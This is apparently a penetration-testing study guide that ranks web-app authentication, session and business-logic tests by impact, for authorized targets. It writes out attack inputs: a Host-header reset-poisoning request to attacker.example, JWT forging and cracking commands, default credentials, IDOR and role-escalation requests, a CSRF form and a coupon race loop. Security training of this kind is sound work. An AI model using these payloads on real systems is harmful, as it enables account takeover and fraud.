# Phase 5 — Common Attacks: Impact-First Triage

**Format 3 of 3 — ordered by what you'd lose, not where it lives.** Most structures organize by WSTG ID or by where the control sits in the app. This one orders by consequence: test for a full account takeover before a session quirk, test a session quirk before a cosmetic policy gap. If time runs out mid-target, you've already covered the findings that matter most. Authorized targets only.

Each tier assumes the tiers above it have already been tried and either confirmed (stop, you likely have your answer) or ruled out (continue down).

---

## Tier 1 — Full account takeover

*If any of these land, you very likely already have the answer to whatever the scenario is asking — stop and verify before going further.*

**1.1 Password reset takeover.** The highest-value single test in the whole phase.

```text
POST /forgot-password HTTP/1.1
Host: attacker.example

email=<USER_A_EMAIL>
```

A reset link built from the `Host` header leaks the victim's token to an attacker-controlled domain. Also check: token predictability (request two, diff them), token reuse after consumption, and whether the reset step is bound to the requesting account at all (`?token=<A's token>&user_id=<B>`).

**1.2 Auth bypass with zero credentials.**

```text
GET /dashboard                              (forced browsing)
Cookie: authenticated=false → true          (flag tamper)
{"success":false} → {"success":true}        (response tamper)
```

**1.3 Default/known credentials.**

```text
admin:admin   admin:password   root:root
```

**1.4 Forged session token (JWT).**

```bash
jwt_tool <JWT> -X a                                      # alg:none
hashcat -a 0 -m 16500 <JWT_FILE> rockyou.txt              # weak HS256 secret
```

A forged token accepted at a protected endpoint is equivalent in impact to a stolen credential.

---

## Tier 2 — Act as, or see, another account (without full takeover)

*Doesn't hand you the account's credential, but gets you its data or its privilege.*

**2.1 IDOR — horizontal.**

```text
GET /api/orders/1042     (your own, as USER_A)
GET /api/orders/1043     (USER_B's ID, sent as USER_A)
```

**2.2 Privilege escalation — vertical.**

```text
GET /admin/users                              (low-privilege session)
POST /api/users/<MY_ID>/role   {"role":"admin"}
```

**2.3 MFA bypass.** Only matters at this tier if Tier 1's credential/bypass tests actually needed MFA to be defeated — test it as part of completing a Tier 1 finding, not standalone, unless the scenario asks about MFA directly.

```text
GET /dashboard    (after only step 1 of a 2-step login)
```

**2.4 CSRF on a sensitive action.** Forging a request as a logged-in victim (change email, transfer funds) without ever seeing their session.

```html
<form action=".../account/email/change" method="POST" onload="this.submit()">
  <input type="hidden" name="email" value="attacker@evil.example">
</form>
```

---

## Tier 3 — Session-level exposure

*The account itself is still "safe", but the session protecting it is weaker than it should be — often the missing ingredient that turns a Tier 4 finding into a Tier 1/2 one.*

**3.1 Session fixation.**

```text
GET /login;jsessionid=<ATTACKER_CHOSEN>    then log in — same ID after?
```

**3.2 Logout/timeout not enforced server-side.**

```bash
curl -sk ".../account" -b "SESSIONID=<captured_before_logout>"
```

**3.3 Missing cookie attributes.**

```bash
curl -sk -I ".../login" -c - | grep -i set-cookie
```

Missing `HttpOnly` turns any found XSS (Phase 2) into session theft — re-check this tier if Phase 2 found something. Missing `Secure` turns any network position into interception. Missing `SameSite` feeds back into Tier 2's CSRF.

**3.4 Session puzzling.** A value set by one flow, trusted by another.

```text
Start a password-reset flow partway (sets session.user), then hit the main login's "remember" logic in the same session — does it trust session.user without the password check?
```

**3.5 Weak entropy / concurrent sessions unchallenged.**

```text
Compare several captured session IDs for a pattern; open the same session from two source IPs.
```

---

## Tier 4 — Business process abuse

*Usually doesn't compromise an account, but directly costs the business money or breaks an intended process — test when the scenario names a workflow (checkout, coupon, multi-step form).*

**4.1 Price/quantity/total tamper.**

```json
{"price":99.99} → {"price":0.01}
```

Only a finding if the response total actually reflects the tampered value.

**4.2 Workflow step skipping.**

```text
POST /checkout/confirm    (without ever hitting /checkout/pay)
```

**4.3 Replay / race condition on a one-time action.**

```bash
for i in 1 2 3 4 5; do curl -sk -X POST ".../coupon/redeem" --data "code=SAVE20" & done; wait
```

**4.4 Rate/quantity limits and abuse defenses.**

```text
Exceed the stated cap; resubmit past a CAPTCHA/rate-limit without actually re-solving it.
```

---

## Tier 5 — Policy and hygiene gaps

*Real findings, but low standalone impact — the ones to mop up last, or to report as supporting evidence alongside a higher tier.*

- Account enumeration (`IDNT-04`) via login/register/reset response diffing.
- Weak password policy (`ATHN-07`) — trivial passwords accepted.
- Weak lockout threshold or a spoofable reset key (`ATHN-03`).
- Browser cache not disabled on sensitive pages post-logout (`ATHN-06`).
- Low-entropy security questions (`ATHN-08`).
- Missing HSTS header or no HTTP→HTTPS redirect (`CONF-07`).
- Predictable username policy (`IDNT-05`), predictable account-provisioning temp passwords (`IDNT-03`).

---

## How to use the tiers under time pressure

1. **Always try Tier 1 first, regardless of what the scenario seems to be about.** A reset-link test costs one request; the payoff if it lands is the largest in the phase.
2. **If the scenario explicitly names a workflow (checkout, coupon, a specific form), jump straight to Tier 4** — don't work top-down through tiers that clearly don't apply to a business-logic question.
3. **A Tier 3 finding is worth reporting even without a Tier 1/2 chain** — but before stopping, ask whether it *feeds* one (missing `HttpOnly` + a Phase 2 XSS; a puzzling session attribute + an already-confirmed IDOR).
4. **Tier 5 findings are the ones to batch at the end**, once a target's higher tiers are exhausted — they rarely answer a scenario question on their own, but completeness checks (block M-style close-out) still expect them recorded.

Primary playbook and prose explanations: [🧭 phase-walkthrough.md](<../🧭 phase-walkthrough.md>). Payload variants and tool references: [📜 cheatsheet.md](<../📜 cheatsheet.md>).
